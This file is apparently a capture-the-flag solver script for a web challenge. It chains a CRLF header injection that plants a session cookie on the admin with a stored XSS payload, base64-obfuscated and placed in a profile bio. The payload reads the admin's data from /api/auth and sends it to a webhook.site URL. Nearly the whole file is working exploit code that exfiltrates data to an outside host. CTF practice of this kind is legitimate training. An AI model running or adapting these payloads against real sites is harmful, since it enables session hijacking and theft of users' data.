import requests
import sys
import random
import base64
import time

# -----------------------
# Args check
# -----------------------
if len(sys.argv) != 2:
    print("Usage: python3 solver.py host:port")
    print("Example: python3 solver.py 127.0.0.1:1337")
    sys.exit(1)

hostURL = 'http://' + sys.argv[1]

userName = f'rayhan0x{random.randint(1111,9999)}'
userPwd  = f'rayhan0x{random.randint(1111,9999)}'

# -----------------------
# Webhook helper
# -----------------------
class WEBHOOK:
    def __init__(self):
        self.url = "https://webhook.site"
        try:
            resp = requests.post(
                f'{self.url}/token',
                json={"actions": True, "alias": "xss-poc", "cors": False},
                timeout=15
            )
            self.token = resp.json()['uuid']
        except Exception:
            print("[!] Couldn't reach webhook.site")
            sys.exit(1)

    def get_flag(self):
        try:
            resp = requests.get(
                f'{self.url}/token/{self.token}/request/latest',
                timeout=15
            )
            return resp.json()['query']['flag']
        except Exception:
            return False

    def destroy(self):
        requests.delete(f'{self.url}/token/{self.token}', timeout=15)

# -----------------------
# API actions
# -----------------------
def register():
    data = {
        "username": userName,
        "email": f"{userName}@gmail.com",
        "password": userPwd
    }
    r = requests.post(f"{hostURL}/api/register", json=data)
    if r.status_code != 201:
        print("[-] Register failed")
        sys.exit(1)

def login():
    data = {"username": userName, "password": userPwd}
    r = requests.post(f"{hostURL}/api/login", json=data)
    session = r.cookies.get("session")
    if not session:
        print("[-] Login failed")
        sys.exit(1)
    return session

# -----------------------
# Payloads
# -----------------------
def generate_xss_payload(webhook_url):
    js = f"""
fetch('/api/auth')
.then(r => r.json())
.then(d => {{
    new Image().src = '{webhook_url}?flag=' + d.user.flag;
}});
"""
    b64 = base64.b64encode(js.encode()).decode()
    return f"<img src=x onerror=eval(atob('{b64}'))>"

def update_profile(session, payload):
    data = {
        "username": userName,
        "email": f"{userName}@gmail.com",
        "bio": payload
    }
    r = requests.post(
        f"{hostURL}/api/profile",
        json=data,
        cookies={"session": session}
    )
    if r.status_code != 200:
        print("[-] Profile update failed")
        sys.exit(1)

def generate_crlf_payload(session):
    return (
        "/invite/aaa%0D%0A"
        f"Set-Cookie:%20session={session};%20Path=/api/profile"
    )

def report_to_admin(session, payload):
    data = {"postThread": payload, "reason": "I breathe JS"}
    r = requests.post(
        f"{hostURL}/api/report",
        json=data,
        cookies={"session": session}
    )
    if r.status_code != 200:
        print("[-] Report failed")
        sys.exit(1)

# -----------------------
# Main
# -----------------------
def main():
    print("[+] Registering user")
    register()

    print("[+] Logging in")
    session = login()

    print("[+] Creating webhook")
    webhook = WEBHOOK()
    webhook_url = f"{webhook.url}/{webhook.token}"

    print("[+] Injecting XSS")
    xss = generate_xss_payload(webhook_url)
    update_profile(session, xss)

    print("[+] Sending CRLF to admin")
    crlf = generate_crlf_payload(session)
    report_to_admin(session, crlf)

    print("[+] Waiting for flag...")
    while True:
        flag = webhook.get_flag()
        if flag:
            break
        time.sleep(3)

    print(f"[✓] FLAG: {flag}")
    webhook.destroy()

if __name__ == "__main__":
    main()
